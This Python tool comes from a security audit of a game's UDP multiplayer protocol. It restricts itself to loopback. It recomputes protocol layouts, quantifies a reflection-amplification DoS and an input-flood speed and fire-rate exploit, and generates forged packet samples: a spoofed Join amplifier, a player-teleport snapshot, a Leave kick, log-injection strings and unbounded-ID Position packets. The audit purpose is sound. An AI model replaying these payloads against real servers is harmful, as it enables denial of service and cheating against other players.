#!/usr/bin/env python3
"""netcode_probe.py —— Steel Front UDP 联机协议的**离线/回环**取证与预算工具。

零第三方依赖（只用 stdlib），**只允许回环地址**（非回环目标一律拒绝，exit=3）。
它不扫描、不爆破、不连接任何外部主机；用途是给
`docs/security/netcode-audit-2026-10-24.md` 里的每条结论提供可复算的数字与可重放的报文。

子命令
------
  layout     协议布局自检：把 `src/net.rs` 的 encode/decode 布局独立实现一遍，
             逐条核对常量与实测字节数（布局漂移 = 本工具报错，而不是静默通过）。
  budget     用真实常量算三笔账：反射放大比、每包位移/射速乘数、投射物堆积。
  artifacts  生成伪造报文的十六进制样本（默认写到 docs/security/artifacts/）。
  mock       回环上的**等价状态机**复现：
               reflect  —— 一个 Join 换来持续整帧快照（放大比是实测出来的字节数）
               move     —— 每收一个 Input 包就推进一次（速度/射速乘数实测）

判据（本仓库惯例：工具必须能"红"）
-----------------------------------
* `layout` 任何一条不符 → 退出码 1 并指出是哪一条；
* `mock reflect` 放大比 < 2.0 → 退出码 1（说明服务端没有"登记即广播"的行为）；
* `mock move` 每包乘数 != 包数 → 退出码 1；
* 非回环目标 → 退出码 3（不跑，而不是"跑了但没结果"）。

用法
----
  python3 tools/security/netcode_probe.py layout
  python3 tools/security/netcode_probe.py budget --npcs 128 --tick-hz 60
  python3 tools/security/netcode_probe.py artifacts
  python3 tools/security/netcode_probe.py mock reflect --seconds 2 --npcs 128
  python3 tools/security/netcode_probe.py mock move --seconds 1 --packets-per-frame 10
"""

from __future__ import annotations

import argparse
import math
import socket
import struct
import sys
import time
from pathlib import Path

# ── 协议常量：逐条对应 src/net.rs 的 `pub const` ────────────────────────────────
MAGIC = 0x53              # src/net.rs:56  PROTOCOL_MAGIC
VERSION = 0x01            # src/net.rs:58  PROTOCOL_VERSION
HEADER_LEN = 5            # src/net.rs:60  HEADER_LEN
SESSION_VERSION = 2       # src/net.rs:63  SESSION_VERSION
MAX_DATAGRAM = 65507      # src/net.rs:67  MAX_DATAGRAM
MAX_SNAPSHOT_NPCS = 1024  # src/net.rs:69  MAX_SNAPSHOT_NPCS
NET_PLAYER_BASE = 100_000 # src/net.rs:93  NET_PLAYER_BASE

# MessageType（src/net.rs:107-124）
T_JOIN, T_LEAVE, T_POSITION, T_ACTION = 0x01, 0x02, 0x03, 0x04
T_SNAPSHOT, T_INPUT, T_OBJECTIVE, T_REFUSE = 0x05, 0x06, 0x07, 0x08

# 每条消息的**固定**载荷字节数（不含头）。可变部分单独算。
FIXED_PAYLOAD = {
    "leave": 5,      # player_id(4) + reason(1)
    "action": 9,     # player_id(4) + action_id(1) + value(4)
    "position": 24,  # player_id(4) + seq(4) + pos(12) + rot(4)
    "input": 21,     # seq(4) + time(4) + 5×bool(5) + yaw(4) + pitch(4)
    "snapshot_head": 30,   # seq(4)+time(4)+player_id(4)+player(16)+count(2)
    "objective_head": 11,  # seq(4)+time(4)+rule_len(1)+count(2)
}
NPC_WIRE_BYTES = 26  # id(4) + pos(12) + facing(4) + hp(4) + team(1) + firing(1)

# 服务端/客户端逻辑常量（用于 budget/mock 的等价模型）
MOVE_SPEED = 4.6          # src/engine/game/net.rs:350  `4.6 * dt`
FIRE_ACCUM_GATE = 0.12    # src/engine/game/net.rs:386  `fire_accum >= 0.12`
PROJ_LIFETIME = 2.0       # src/engine/game/weapons.rs:208 REMOTE_LIFETIME
MAX_CLIENTS = 64          # src/net.rs:931  MAX_CLIENTS
SERVER_TIMEOUT = 5.0      # src/net.rs:88   SERVER_TIMEOUT
PLAYER_RADIUS = 0.45      # src/engine/game/net.rs:376 `resolve_circle_static(.., 0.45)`
# 一个"能穿过去"的判据：单步位移 > 半径 + 常见薄墙半厚(0.30m) 即可跨过接触判定
WALL_STEP_THRESHOLD = PLAYER_RADIUS + 0.30


# ── 编解码（独立实现，用于核对 Rust 侧布局） ──────────────────────────────────

def _hdr(ty: int, payload: bytes) -> bytes:
    if len(payload) > 0xFFFF:
        raise ValueError(f"payload {len(payload)}B 超出 u16 长度字段")
    return bytes([MAGIC, VERSION, ty]) + struct.pack(">H", len(payload)) + payload


def enc_join(player_id: int, name: str, version: int) -> bytes:
    nb = name.encode("utf-8")[:255]
    return _hdr(T_JOIN, struct.pack(">I", player_id) + bytes([len(nb)]) + nb + struct.pack(">H", version))


def enc_leave(player_id: int, reason: int) -> bytes:
    return _hdr(T_LEAVE, struct.pack(">I", player_id) + bytes([reason & 0xFF]))


def enc_input(seq: int, t: float, flags: tuple[bool, bool, bool, bool, bool],
              yaw: float, pitch: float) -> bytes:
    p = struct.pack(">If", seq, t) + bytes(1 if b else 0 for b in flags)
    return _hdr(T_INPUT, p + struct.pack(">ff", yaw, pitch))


def enc_snapshot(seq: int, t: float, player_id: int, player: tuple[float, float, float, float],
                 npcs: list[tuple[int, float, float, float, float, float, int, int]]) -> bytes:
    p = struct.pack(">IfI", seq, t, player_id) + struct.pack(">ffff", *player)
    p += struct.pack(">H", len(npcs))
    for (nid, x, y, z, facing, hp, team, firing) in npcs:
        p += struct.pack(">Ifffff", nid, x, y, z, facing, hp) + bytes([team & 0xFF, firing & 0xFF])
    return _hdr(T_SNAPSHOT, p)


def enc_refuse(reason: str) -> bytes:
    rb = reason.encode("utf-8")[:255]
    return _hdr(T_REFUSE, bytes([len(rb)]) + rb)


def enc_objective(seq: int, t: float, rule: str, points: list[tuple[str, int, float]]) -> bytes:
    rb = rule.encode("utf-8")[:255]
    p = struct.pack(">If", seq, t) + bytes([len(rb)]) + rb + struct.pack(">H", len(points))
    for (pid, owner, prog) in points:
        pb = pid.encode("utf-8")[:255]
        p += bytes([len(pb)]) + pb + bytes([owner & 0xFF]) + struct.pack(">f", prog)
    return _hdr(T_OBJECTIVE, p)


def decode(buf: bytes) -> dict:
    """与 `NetworkMessage::decode` 同语义的最小实现（含 magic/版本/长度/尾随校验）。"""
    if len(buf) < HEADER_LEN:
        raise ValueError("Truncated")
    if buf[0] != MAGIC:
        raise ValueError(f"InvalidMagic 0x{buf[0]:02x}")
    if buf[1] != VERSION:
        raise ValueError(f"UnsupportedVersion {buf[1]}")
    ty = buf[2]
    plen = struct.unpack(">H", buf[3:5])[0]
    total = HEADER_LEN + plen
    if len(buf) < total:
        raise ValueError("Truncated")
    if len(buf) > total:
        raise ValueError("TrailingData")
    p = buf[HEADER_LEN:]
    off = 0

    def u8():
        nonlocal off
        v = p[off]
        off += 1
        return v

    def u32():
        nonlocal off
        v = struct.unpack_from(">I", p, off)[0]
        off += 4
        return v

    def f32():
        nonlocal off
        v = struct.unpack_from(">f", p, off)[0]
        off += 4
        if not math.isfinite(v):
            raise ValueError("NonFiniteField")
        return v

    def take(n):
        nonlocal off
        if off + n > len(p):
            raise ValueError("Truncated")
        v = p[off:off + n]
        off += n
        return v

    out: dict = {"type": ty}
    if ty == T_JOIN:
        out["player_id"] = u32()
        n = u8()
        out["name"] = take(n).decode("utf-8")
        out["version"] = struct.unpack(">H", take(2))[0]
    elif ty == T_LEAVE:
        out["player_id"] = u32()
        out["reason"] = u8()
    elif ty == T_POSITION:
        out["player_id"] = u32()
        out["seq"] = u32()
        out["pos"] = (f32(), f32(), f32())
        out["rot"] = f32()
    elif ty == T_ACTION:
        out["player_id"] = u32()
        out["action_id"] = u8()
        out["value"] = f32()
    elif ty == T_SNAPSHOT:
        out["seq"] = u32()
        out["time"] = f32()
        out["player_id"] = u32()
        out["player"] = (f32(), f32(), f32(), f32())
        n = struct.unpack(">H", take(2))[0]
        npcs = []
        for _ in range(n):  # 与 Rust 一致：逐条读，越界即 Truncated
            nid = u32()
            pos = (f32(), f32(), f32())
            facing = f32()
            hp = f32()
            team = u8()
            firing = u8()
            npcs.append((nid, *pos, facing, hp, team, firing))
        out["npcs"] = npcs
    elif ty == T_INPUT:
        out["seq"] = u32()
        out["time"] = f32()
        out["flags"] = tuple(bool(u8()) for _ in range(5))
        out["yaw"] = f32()
        out["pitch"] = f32()
    elif ty == T_OBJECTIVE:
        out["seq"] = u32()
        out["time"] = f32()
        n = u8()
        out["rule"] = take(n).decode("utf-8")
        cnt = struct.unpack(">H", take(2))[0]
        pts = []
        for _ in range(cnt):
            ln = u8()
            pid = take(ln).decode("utf-8")
            pts.append((pid, u8(), f32()))
        out["points"] = pts
    elif ty == T_REFUSE:
        n = u8()
        out["reason"] = take(n).decode("utf-8")
    else:
        raise ValueError(f"UnknownMessageType {ty:#x}")
    if off != len(p):
        raise ValueError("TrailingData")
    return out


# ── 回环守卫 ──────────────────────────────────────────────────────────────────

class NonLoopbackRefused(RuntimeError):
    pass


def assert_loopback(host: str) -> None:
    """只放行 127.0.0.0/8 与 ::1。本工具**永不对非本机地址发包**。"""
    if host in ("localhost", "::1"):
        return
    parts = host.split(".")
    if len(parts) == 4 and parts[0] == "127" and all(x.isdigit() and 0 <= int(x) <= 255 for x in parts):
        return
    raise NonLoopbackRefused(
        f"拒绝向 {host!r} 发包：本工具只做回环验证（审计文档 §2 的约束）。"
        " 需要现场验证时请自行在隔离实验网内重放 artifacts/ 里的报文。"
    )


# ── layout：布局自检 ─────────────────────────────────────────────────────────

def cmd_layout(_args) -> int:
    checks: list[tuple[str, bool, str]] = []

    def chk(name: str, ok: bool, detail: str) -> None:
        checks.append((name, ok, detail))

    # 1) 定长载荷
    fixed = {
        "leave": enc_leave(1, 0),
        "action": _hdr(T_ACTION, struct.pack(">IBf", 1, 2, 0.0)),
        "position": _hdr(T_POSITION, struct.pack(">IIffff", 1, 1, 0, 0, 0, 0)),
        "input": enc_input(1, 0.0, (False,) * 5, 0.0, 0.0),
    }
    for key, body in fixed.items():
        got = len(body) - HEADER_LEN
        chk(f"{key} 载荷", got == FIXED_PAYLOAD[key], f"实测 {got}B / 期望 {FIXED_PAYLOAD[key]}B")
    for n in (0, 1, 128, MAX_SNAPSHOT_NPCS):
        npcs = [(i, 0.0, 0.0, 0.0, 0.0, 100.0, 0, 0) for i in range(n)]
        got = len(enc_snapshot(1, 0.0, 0, (0, 0, 0, 0), npcs)) - HEADER_LEN
        expect = FIXED_PAYLOAD["snapshot_head"] + n * NPC_WIRE_BYTES
        chk(f"snapshot(n={n}) 载荷", got == expect, f"实测 {got}B / 期望 {expect}B")
    got_obj = len(enc_objective(1, 0.0, "CapturePoints", [])) - HEADER_LEN
    chk("objective(n=0) 载荷", got_obj == FIXED_PAYLOAD["objective_head"] + len("CapturePoints"),
        f"实测 {got_obj}B")

    # 2) 头 + 版本 + 魔数
    chk("header=5B", HEADER_LEN == 5, f"HEADER_LEN={HEADER_LEN}")
    j = enc_join(0, "steel", SESSION_VERSION)
    chk("join('steel') 总长", len(j) == HEADER_LEN + 4 + 1 + 5 + 2, f"实测 {len(j)}B")
    chk("头字节 = 53 01 01 .. ..", j[:3] == bytes([0x53, 0x01, 0x01]), j[:5].hex())
    chk("长度字段 BE", struct.unpack(">H", j[3:5])[0] == len(j) - HEADER_LEN,
        f"声明 {struct.unpack('>H', j[3:5])[0]}B")

    # 3) 往返 + 拒绝路径
    rt = decode(j)
    chk("join 往返", rt["name"] == "steel" and rt["version"] == SESSION_VERSION, str(rt))
    cases = [
        ("坏魔数", bytes([0x52]) + j[1:], "InvalidMagic"),
        ("坏版本", bytes([j[0], 0x09]) + j[2:], "UnsupportedVersion"),
        ("未知类型", bytes([j[0], j[1], 0x7F]) + j[3:], "UnknownMessageType"),
        ("截断", j[:-1], "Truncated"),
        ("尾随", j + b"\x00", "TrailingData"),
    ]
    for name, buf, want in cases:
        try:
            decode(buf)
            chk(f"拒绝：{name}", False, "竟然被接受了")
        except ValueError as e:
            chk(f"拒绝：{name}", want in str(e), f"{e}")

    # 4) 非有限浮点
    bad = bytearray(enc_input(1, 0.0, (False,) * 5, 0.0, 0.0))
    bad[-4:] = struct.pack(">f", float("nan"))
    try:
        decode(bytes(bad))
        chk("拒绝：NaN 视角", False, "NaN 被接受")
    except ValueError as e:
        chk("拒绝：NaN 视角", "NonFiniteField" in str(e), str(e))

    # 5) 单包上限
    big = enc_snapshot(1, 0.0, 0, (0, 0, 0, 0),
                       [(i, 0, 0, 0, 0, 100, 0, 0) for i in range(MAX_SNAPSHOT_NPCS)])
    chk("最大快照 ≤ MAX_DATAGRAM", len(big) <= MAX_DATAGRAM, f"{len(big)}B / 上限 {MAX_DATAGRAM}B")
    # u16 长度字段的余量（超过即静默截断）
    headroom = 0xFFFF - (len(big) - HEADER_LEN)
    chk("长度字段余量 > 0", headroom > 0, f"还差 {headroom}B 就到 u16 上限")

    width = max(len(n) for n, _, _ in checks)
    bad_n = 0
    print("== layout 自检（独立实现 vs src/net.rs 的布局合同）==")
    for name, ok, detail in checks:
        print(f"  [{'OK' if ok else 'FAIL'}] {name.ljust(width)}  {detail}")
        bad_n += 0 if ok else 1
    print(f"\n{len(checks) - bad_n}/{len(checks)} 通过")
    return 0 if bad_n == 0 else 1


# ── budget：三笔账 ──────────────────────────────────────────────────────────

def cmd_budget(args) -> int:
    tick = args.tick_hz
    join_b = len(enc_join(0, "steel", SESSION_VERSION))
    print("== 1) 反射放大：1 个伪造源地址的 Join → 持续整帧快照 ==")
    print(f"  触发包 Join = {join_b} B（name='steel'，src/net.rs:477-486 / handle_join:1048）")
    print(f"  服务器每 tick 广播一次（src/engine/game/net.rs:254 broadcast(None)），tick={tick} Hz")
    print(f"  {'NPC 数':>7} {'单帧快照':>10} {'放大比':>8} {'单受害者':>11} {'×{MAX_CLIENTS} 名额':>14}")
    for n in sorted({128, 512, args.npcs, MAX_SNAPSHOT_NPCS}):
        snap = HEADER_LEN + FIXED_PAYLOAD["snapshot_head"] + n * NPC_WIRE_BYTES
        per_s = snap * tick
        print(f"  {n:>7} {snap:>9} B {snap / join_b:>7.1f}× {per_s / 1e6:>9.2f} MB/s "
              f"{per_s * MAX_CLIENTS / 1e6:>12.2f} MB/s")
    snap_at = HEADER_LEN + FIXED_PAYLOAD["snapshot_head"] + args.npcs * NPC_WIRE_BYTES
    print(f"  ⇒ 以 {args.npcs} NPC 计：{snap_at / join_b:.0f}× 放大，单受害者 "
          f"{snap_at * tick / 1e3:.0f} KB/s；占满 {MAX_CLIENTS} 个名额 = "
          f"{snap_at * tick * MAX_CLIENTS / 1e6:.1f} MB/s 出向带宽（每 {SERVER_TIMEOUT:.0f}s 续一次 Join 即可维持）")

    print("\n== 2) 每包乘数：Input 无 seq 去重、无速率限制（src/engine/game/net.rs:143,197,350,385）==")
    dt = 1.0 / tick
    print(f"  服务端 dt 固定取帧时（{dt * 1000:.2f} ms），**每收到一个 Input 包推进一次** 4.6*dt = "
          f"{MOVE_SPEED * dt:.4f} m")
    print(f"  {'包/帧':>6} {'速度 m/s':>10} {'每步 m':>8} {'单步穿墙?':>10} {'射速 发/s':>10} {'活弹丸':>8}")
    for k in (1, 2, 8, 10, 20, 100):
        step = MOVE_SPEED * dt * k
        spd = step * tick
        # accum 每包 += dt，够 0.12 就清零并打一发 ⇒ 每秒发数 = k/0.12（**没有每帧上限**）
        shots = k / FIRE_ACCUM_GATE
        live = shots * PROJ_LIFETIME
        print(f"  {k:>6} {spd:>10.2f} {step:>8.3f} {'是' if step > WALL_STEP_THRESHOLD else '否':>10} "
              f"{shots:>10.0f} {live:>8.0f}")
    print(f"  基线：正常客户端 1 包/帧 = {MOVE_SPEED:.1f} m/s、{1 / FIRE_ACCUM_GATE:.1f} 发/s")
    print(f"  穿墙判据：单步 > 半径 {PLAYER_RADIUS:.2f} + 薄墙半厚 0.30 = {WALL_STEP_THRESHOLD:.2f} m "
          f"⇒ {MAX_CLIENTS} 名额外只需 {math.ceil(WALL_STEP_THRESHOLD / (MOVE_SPEED * dt))} 包/帧")

    print("\n== 3) 投射物堆积（fire_remote 不扣弹、无上限：weapons.rs:205-222）==")
    for k in (10, 100):
        frames = k / FIRE_ACCUM_GATE
        live = frames * PROJ_LIFETIME
        print(f"  {k} 包/帧 → {frames:.0f} 发/s → 同时存活 ≈ {live:.0f} 个弹丸；"
              f"每个弹丸每帧对 world.bodies 全量做线段-AABB 测试（weapons.rs:552-610）")
    print("  ⇒ 单客户端即可把服务端帧时间打满（无需任何越权，Join 就够）")
    return 0


# ── artifacts：伪造报文样本 ──────────────────────────────────────────────────

def cmd_artifacts(args) -> int:
    out = Path(args.out)
    out.mkdir(parents=True, exist_ok=True)
    own_id = 7
    victim_eid = NET_PLAYER_BASE + own_id

    files: list[tuple[str, bytes, str]] = []

    files.append((
        "join_amplifier.bin",
        enc_join(0, "steel", SESSION_VERSION),
        f"反射放大触发包（{len(enc_join(0, 'steel', SESSION_VERSION))}B）。"
        "把源地址伪造成受害者，服务器登记后按 tick 单播整帧快照；每 <5s 重发一次即可维持。",
    ))
    files.append((
        "snapshot_teleport.bin",
        enc_snapshot(1, 0.0, 0, (0.0, 0.0, 0.0, 0.0),
                     [(victim_eid, 500.0, 0.0, 500.0, 0.0, 100.0, 1, 0)]),
        f"伪造快照：实体 id={victim_eid}（NET_PLAYER_BASE+{own_id}）被放到 (500,0,500)。"
        "客户端 game/net.rs:318-327 在距离 >3m 时**硬对齐本机玩家坐标** ⇒ 直接把玩家瞬移。",
    ))
    files.append((
        "leave_kick.bin",
        enc_leave(3, 2),
        "伪造 Leave（1 包）：game/net.rs:146-149 → server.unregister(from) ⇒ 注册表项被摘掉，"
        "该玩家在所有人快照里消失，客户端 3s 后判超时重连（新 id）。",
    ))
    files.append((
        "refuse_log_inject.bin",
        enc_refuse("ver\nnet: server clients=0 seq=0 npcs=0"),
        "伪造 Refuse（仅未握手时生效）：net.rs:1402-1406 用 `{}` 原样写日志，"
        "reason 里的换行可伪造整行日志（日志是本仓多数验收判据的依据）。",
    ))
    files.append((
        "objective_log_inject.bin",
        enc_objective(1, 0.0, "CapturePoints\nnet: 清理 0 个已离场远端实体", [("A", 1, 0.5)]),
        "伪造 ObjectiveState：rule_kind 进 game/net.rs:112-120 的日志行，同理可伪造日志行。",
    ))
    # 一帧的输入洪泛（10 包/帧，用于穿墙/超射速）
    frame = b"".join(
        enc_input(i, 0.0, (True, False, False, False, True), 0.0, 0.0) for i in range(10)
    )
    files.append((
        "input_flood_frame.bin",
        frame,
        f"一帧 10 个 Input（每个 {len(enc_input(0, 0, (True,)*5, 0, 0))}B，共 {len(frame)}B）："
        "服务端每个都推进一次 4.6*dt 并累积 fire_accum ⇒ 速度 ×10、射速 ×N，且无弹药/无冷却上限。",
    ))
    files.append((
        "position_unbounded_ids.bin",
        b"".join(
            _hdr(T_POSITION, struct.pack(">IIffff", 0x7FFF_0000 + i, i, 0.0, 0.0, 0.0, 0.0))
            for i in range(8)
        ),
        "8 条 Position，player_id 各不相同且都不存在（net.rs:1247-1258 对未知 id 直接 insert）"
        "⇒ remote_players 无上限增长，且 prune 只在 entities 有删除时才联动（net.rs:1423-1437）。",
    ))

    for name, data, note in files:
        p = out / name
        p.write_bytes(data)
        print(f"  写出 {p}  ({len(data)}B)")
        hexs = data.hex()
        print(f"       {hexs[:96]}{'…' if len(hexs) > 96 else ''}")
        print(f"       {note}")
    print(f"\n共 {len(files)} 个样本 → {out}/")
    print("重放约束：只允许在隔离实验网/回环重放；本工具本身不会发送这些报文。")
    return 0


# ── mock：回环上的等价状态机 ────────────────────────────────────────────────

def _now() -> float:
    return time.monotonic()


def _mock_reflect(args) -> int:
    """复现 `Server::register` + `broadcast` 的等价行为，实测放大比。

    诚实说明：这里用**真实源地址**（不伪造），因此测的是"登记即广播"这一半；
    伪造源地址只是让这些字节落到受害者而不是探测器。放大比与源地址无关。
    """
    npcs = [(i, float(i), 0.0, 0.0, 0.0, 100.0, 0, 0) for i in range(args.npcs)]
    snap = enc_snapshot(1, 0.0, 0, (0.0, 0.0, 0.0, 0.0), npcs)

    srv = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    srv.bind((args.host, 0))
    srv.setblocking(False)
    srv_addr = srv.getsockname()
    assert_loopback(srv_addr[0])

    probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    probe.bind((args.host, 0))
    probe.setblocking(False)

    join = enc_join(0, "steel", SESSION_VERSION)
    probe.sendto(join, srv_addr)

    registered: set = set()
    bytes_out = 0
    frames = 0
    payload_bytes_in = 0
    t0 = _now()
    next_tick = t0
    tick_dt = 1.0 / args.tick_hz
    while _now() - t0 < args.seconds:
        # 收包（= step_net_server 的 while let Ok(Some(..)) 循环）
        while True:
            try:
                data, src = srv.recvfrom(65535)
            except BlockingIOError:
                break
            payload_bytes_in += len(data)
            msg = decode(data)
            if msg["type"] == T_JOIN and msg["version"] == SESSION_VERSION and src not in registered:
                registered.add(src)  # = Server::register：**只看源地址**
        if _now() >= next_tick:
            next_tick += tick_dt
            for dst in registered:  # = broadcast(None)
                srv.sendto(snap, dst)
                bytes_out += len(snap)
            frames += 1

    # 探测器把收到的都读掉（避免内核缓冲反压影响测量）
    got = 0
    while True:
        try:
            d, _ = probe.recvfrom(65535)
            got += len(d)
        except BlockingIOError:
            break
    got += bytes_out  # 本进程内已发出的量（读不完的部分按已发计）

    print("== mock reflect：1 个 Join 换来的持续广播 ==")
    print(f"  服务器 {srv_addr}  probe={probe.getsockname()}")
    print(f"  收到触发流量 {payload_bytes_in}B（{join.__len__()}B 的 Join）")
    print(f"  广播 {frames} 帧 × {len(snap)}B = {bytes_out}B（{args.seconds:.1f}s，{args.tick_hz} Hz）")
    ratio = bytes_out / max(1, payload_bytes_in)
    sustained = (bytes_out / args.seconds) / max(1e-9, payload_bytes_in / args.seconds)
    print(f"  单包放大比 = {ratio:.1f}×（总出/总入，入包含一次性 Join）")
    print(f"  持续放大比 = {sustained:.1f}×（出向 {bytes_out / args.seconds / 1e3:.0f} KB/s ÷ 入向 "
          f"{payload_bytes_in / args.seconds:.1f} B/s）；续 Join 只需 1 包 / {SERVER_TIMEOUT:.0f}s")
    print(f"  名额上限 {MAX_CLIENTS} ⇒ 峰值 {bytes_out / args.seconds * MAX_CLIENTS / 1e6:.1f} MB/s")
    ok = ratio >= 2.0
    print(f"  判据（放大比 ≥ 2×）：{'PASS' if ok else 'FAIL —— 服务端没有登记即广播的行为？'}")
    return 0 if ok else 1


def _mock_move(args) -> int:
    """复现 `apply_net_player_input` 的等价行为：**每个 Input 包推进一次**。

    服务端侧逻辑（src/engine/game/net.rs:340-401）:
      p.pos += dir * (4.6 * dt)          # 每包一次
      p.fire_accum += dt                 # 每包一次
      if input.fire and accum >= 0.12: 发一发（fire_remote，不扣弹）
    """
    dt = 1.0 / args.tick_hz
    srv = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    srv.bind((args.host, 0))
    srv.setblocking(False)
    srv_addr = srv.getsockname()
    assert_loopback(srv_addr[0])

    cli = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    cli.bind((args.host, 0))
    cli.setblocking(False)

    x = z = 0.0
    accum = 0.0
    shots = 0
    packets = 0
    peak_live = 0
    live: list[float] = []

    t0 = _now()
    next_tick = t0
    frame = 0
    while _now() - t0 < args.seconds:
        if _now() >= next_tick:
            next_tick += dt
            frame += 1
            # 客户端：一帧发 K 个包（seq 递增，服务端**不看 seq**）
            for _ in range(args.packets_per_frame):
                packets += 1
                cli.sendto(enc_input(packets, 0.0, (True, False, False, False, True), 0.0, 0.0), srv_addr)
            # 服务端：把队列里的包**逐个**应用
            while True:
                try:
                    data, _src = srv.recvfrom(65535)
                except BlockingIOError:
                    break
                m = decode(data)
                if m["type"] != T_INPUT:
                    continue
                assert m["flags"][0], "forward 标志应在编码/解码往返中保持"
                # 方向：yaw=0 ⇒ forward = (-sin0, -cos0) = (0,-1)（game/net.rs:32-53）
                x += 0.0 * MOVE_SPEED * dt
                z += -1.0 * MOVE_SPEED * dt
                accum += dt
                if m["flags"][4] and accum >= FIRE_ACCUM_GATE:
                    accum = 0.0
                    shots += 1
                    live.append(_now() + PROJ_LIFETIME)
            live = [e for e in live if e > _now()]
            peak_live = max(peak_live, len(live))

    elapsed = _now() - t0
    dist = abs(z)
    speed = dist / max(1e-9, elapsed)
    print("== mock move：每包一次推进（服务端无 seq 去重 / 无速率限制）==")
    print(f"  {packets} 个 Input / {frame} 帧 / {elapsed:.2f}s，{args.packets_per_frame} 包/帧")
    print(f"  位移 {dist:.1f} m ⇒ 实测等效速度 {speed:.1f} m/s（基线 {MOVE_SPEED:.1f} m/s）")
    print(f"  乘数 = {speed / MOVE_SPEED:.1f}×（期望 ≈ {args.packets_per_frame:.1f}×）")
    print(f"  单步位移 {MOVE_SPEED * dt * args.packets_per_frame:.3f} m（穿墙阈值 {WALL_STEP_THRESHOLD:.2f} m）")
    print(f"  开火 {shots} 发 ⇒ {shots / max(1e-9, elapsed):.0f} 发/s（合法上限 {1 / FIRE_ACCUM_GATE:.1f} 发/s）；"
          f"峰值存活弹丸 {peak_live}")
    ok = abs(speed / MOVE_SPEED - args.packets_per_frame) < 1.0
    print(f"  判据（乘数 == 包数）：{'PASS' if ok else 'FAIL'}")
    return 0 if ok else 1


def cmd_mock(args) -> int:
    # 先判地址，再 bind：否则 bind 会先失败，把"拒绝非回环"变成一条 OSError traceback
    assert_loopback(args.host)
    if args.mode == "reflect":
        return _mock_reflect(args)
    return _mock_move(args)


# ── CLI ────────────────────────────────────────────────────────────────────

def main(argv: list[str]) -> int:
    ap = argparse.ArgumentParser(description="Steel Front UDP 协议取证/预算工具（仅回环）")
    sub = ap.add_subparsers(dest="cmd", required=True)

    sub.add_parser("layout", help="布局自检").set_defaults(fn=cmd_layout)

    b = sub.add_parser("budget", help="放大/乘数/弹丸三笔账")
    b.add_argument("--npcs", type=int, default=128)
    b.add_argument("--tick-hz", type=float, default=60.0)
    b.set_defaults(fn=cmd_budget)

    a = sub.add_parser("artifacts", help="生成伪造报文样本")
    a.add_argument("--out", default="docs/security/artifacts")
    a.set_defaults(fn=cmd_artifacts)

    m = sub.add_parser("mock", help="回环等价状态机")
    m.add_argument("mode", choices=["reflect", "move"])
    m.add_argument("--host", default="127.0.0.1")
    m.add_argument("--seconds", type=float, default=2.0)
    m.add_argument("--npcs", type=int, default=128)
    m.add_argument("--tick-hz", type=float, default=60.0)
    m.add_argument("--packets-per-frame", type=int, default=10)
    m.set_defaults(fn=cmd_mock)

    args = ap.parse_args(argv)
    if getattr(args, "seconds", 0) and args.seconds > 10:
        print("--seconds 上限 10（本工具只做短时回环验证，不做长时间占用）", file=sys.stderr)
        return 2
    try:
        return args.fn(args)
    except NonLoopbackRefused as e:
        print(str(e), file=sys.stderr)
        return 3
    except OSError as e:
        print(f"回环 socket 操作失败：{e}", file=sys.stderr)
        return 2


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
